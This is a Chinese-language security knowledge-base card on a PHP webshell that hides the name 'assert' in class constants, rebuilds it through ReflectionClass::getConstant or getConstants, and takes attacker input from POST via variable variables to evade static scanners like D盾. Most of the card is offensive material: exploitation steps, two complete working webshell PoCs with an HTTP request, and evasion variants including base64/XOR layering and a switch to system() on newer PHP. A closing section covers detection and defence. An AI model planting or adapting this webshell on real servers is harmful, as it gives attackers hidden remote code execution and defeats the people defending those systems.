---
id: web-php-rce-webshell-reflection-class-constant-function-name-evasion
title: PHP 反射类常量载体免杀 WebShell：getConstant/getConstants 拼装 assert 函数名 + 可变变量取参
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-reflection-class-constant-function-name-evasion
tags:
- php
- webshell
- av-bypass
- obfuscation
- reflection
- class-constant
- variable-function
- data-carrier
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V961
  verified_at: '2026-11-18T07:11:43+08:00'
  notes: 已对照原文全文与2张本地图核对：getConstant 标量常量拼 Assert（const a='As'/b='se'/c='rt'，chr(97..99) 取名）与 getConstants 数组常量嵌套 foreach 拼装两种形态的类定义、反射取常量、可变变量取参、变量函数最终调用均与原文代码一致；原文测试环境 PHP 5.6.40（图08 Apache/2.4.39+PHP/5.6.40）为环境版本非受影响区间，未设 affected_versions；assert 字符串求值 PHP<7.2 边界为准确补充。图09 为 newInstance('YXNzZXJ0',) 变体截图，与 skipped 记录相符。未验证点：D盾/牧云扫描效果截图为外链未下载、免杀效果无法从本地图确认，confidence medium 恰当；PoC 未复跑；frontmatter 无 sources/source_url。dedup 顶候选 oop-wrapper-reflection-trait-evasion（cosine 0.94）为 newInstance 包装构造，非同一条链，dedup_review 成立；dup-scan 无涉及本卡 pair。
url: /docs/web/php/rce/web-php-rce-webshell-reflection-class-constant-function-name-evasion/
draft: false
kb_aliases:
- ReflectionClass::getConstant 免杀
- getConstants 免杀 webshell
- 类常量拼装函数名
- 常量碎片拼函数名
- 反射常量马
- D盾查参绕过
---

## 一句话结论

把危险函数名（如 `assert`）拆成多个类常量碎片，让 WebShell 源码中既没有完整函数名、也没有 `$_POST[...]` 这类超全局下标访问；运行时用 `ReflectionClass::getConstant()` 按常量名逐个取回碎片拼接（或 `getConstants()` 返回数组后嵌套拼装），请求参数经可变变量循环批量还原，最后以拼出的字符串做变量函数调用——静态查杀看到的只是一段普通类定义与反射读取，看不到"污点源→敏感函数"的完整特征。

## 原理

- **类常量是运行时仍可读取的普通数据**：`ReflectionClass::getConstant($name)` 按常量名返回常量值，`getConstants()` 返回类中全部常量（不区分可见性）。常量值不参与控制流，静态扫描通常不会把"常量读取 + 字符串拼接"当作函数名重建行为。
- **为什么能绕"查参"**：D盾一类引擎对一句话木马的判定依赖明文特征——危险函数名（`assert`/`eval`/`system`）、超全局下标（`$_POST[`/`$_GET[`）、以及二者的数据流关系。本手法把函数名拆散进类常量（例如 `'As'`+`'se'`+`'rt'`，PHP 函数名大小写不敏感，拼出 `Assert`），把参数取用换成 `foreach (array('_POST') as $r) { foreach ($$r as $k => $v) { $$k = $v; } }` 的可变变量批量赋值，源码中三类明文特征同时消失，静态规则匹配不到完整链路。
- **调用点仍是最小化的变量函数**：拼接结果存放在普通变量里，`$fn($arg)` 在语法上只是"变量作函数调用"，不指向任何具名危险函数；真正执行的函数名由常量数据在运行时决定。
- **成立前提**：最终调用的函数本身仍会被运行时防护（RASP、`disable_functions`）拦截；静态层的绕过不改变执行行为。强 AST/常量折叠分析可先求值常量拼接再识别出 `assert`，因此并非对所有引擎都有效。
- **版本边界**：原文用 `assert` 的字符串求值执行代码，该行为在 PHP 7.2 起弃用、PHP 8.0 移除，因此该形态适用于 PHP < 7.2（原文测试环境为 PHP 5.6.40）；更高版本可把拼装目标换成 `system`/`passthru` 等真实函数（参数语义从"PHP 代码"变为"命令"），或换用其他代码执行原语。

## 触发条件

- 攻击者已能让 PHP 文件落地并被 Web 服务器解析（上传、任意文件写入、日志包含等前置独立于本手法）。
- 使用 `assert` 字符串求值形态时需 PHP < 7.2；若拼装 `system` 等函数则受 `disable_functions` 约束。
- 防护以关键字/正则/参数形态匹配为主，且未对反射读取与常量拼接做常量折叠或语义还原。
- 所拼装的最终函数未被禁用，且请求参数可控。

## 利用步骤

1. 定义载体类，把目标函数名按 2 到 3 段拆成类常量（标量常量或数组常量均可）。
2. 运行时用 `getConstant(chr(...))` 逐字符名取值并拼接；或用 `getConstants()` 取回数组常量后嵌套 `foreach` 拼接。
3. 用可变变量循环从 `$_POST`（或 `$_GET`）批量还原参数变量，循环结束后保留最后一个参数的值。
4. 以拼装出的字符串做变量函数调用，把最后一个参数值作为待执行代码（`assert` 形态）传入。
5. 访问文件确认回显；每次请求可更换最后一次参数以执行不同代码。

## PoC

标量常量 + `getConstant` 形态（PHP < 7.2）：

```php
<?php
class Test
{
    const a = 'As';
    const b = 'se';
    const c = 'rt';
}
$r = new ReflectionClass('Test');
$fn = '';
for ($i = 97; $i <= 99; $i++) {      // chr(97..99) = a, b, c
    $fn .= $r->getConstant(chr($i)); // 拼出 Assert
}
foreach (array('_POST') as $req) {
    foreach ($$req as $k => $v) { $$k = $v; }
}
$fn($v);                              // assert($v)，$v 为最后一个 POST 参数值
```

```http
POST /shell.php HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

a=1&code=phpinfo();
```

数组常量 + `getConstants` 形态：

```php
<?php
class T
{
    const a = array(1 => 'aS', 2 => 'se', 3 => 'rT');
}
$r = new ReflectionClass('T');
$fn = '';
foreach ($r->getConstants() as $arr) {
    foreach ($arr as $piece) { $fn .= $piece; }
}
foreach (array('_POST') as $req) {
    foreach ($$req as $k => $v) { $$k = $v; }
}
$fn($v);
```

两种形态均需 PHP < 7.2 才可由 `assert` 执行字符串；否则把拼接目标改为 `system` 等函数并传入命令。

## 变体与关联

- 载体变体：函数名碎片可放进 doc 注释（`getDocComment`）、静态属性默认值、方法默认参数等类元数据位置；常量只是其中一种。
- 取参变体：`array('_POST', '_GET')` 同时遍历两个超全局，最后一个被遍历的来源（`_GET`）中最后一个参数生效；也可改用 `get_defined_vars()`、`php://input` 解析等通道。
- 编码变体：碎片值可先 base64/rot13/异或，拼接后再解码，形成"常量 + 编码"双层。
- 关联：[[web-php-rce-webshell-doccomment-string-carrier]]（注释作为数据载体读取代码片段）、[[web-php-rce-webshell-oop-wrapper-reflection-trait-evasion]]（ReflectionClass::newInstance 包装与可变变量取参）、[[web-php-rce-webshell-xor-encoded-function-name]]、[[web-php-rce-webshell-sqlite-query-string-function-name]]（其他"函数名不落源码"的载体）。
- 边界：常量折叠/AST 语义分析可还原拼接结果；PHP 8 起 `assert` 不再执行字符串；`disable_functions` 对 `assert` 与执行函数同样有效。

## 检测与防御

- 静态检测：对 `ReflectionClass` 与 `getConstant`/`getConstants` 后接字符串拼接、再出现变量函数调用的组合建立 AST 规则；对类常量做常量折叠，还原可能拼出的函数名；对 `foreach ($$...)` 批量变量赋值模式与"文件内无任何具名函数调用"的空壳类提高风险分。
- 运行时检测：RASP 监控来自变量/反射的调用目标、`assert` 字符串求值与 Web 进程派生子进程；PHP 日志中关注 `assert` 相关告警与异常。
- 防御：升级 PHP 8+ 消除 `assert` 字符串求值；`disable_functions` 覆盖 `assert` 及命令执行函数；上传目录禁止 PHP 解析；采用语义级/字节码级查杀而非纯关键字匹配。
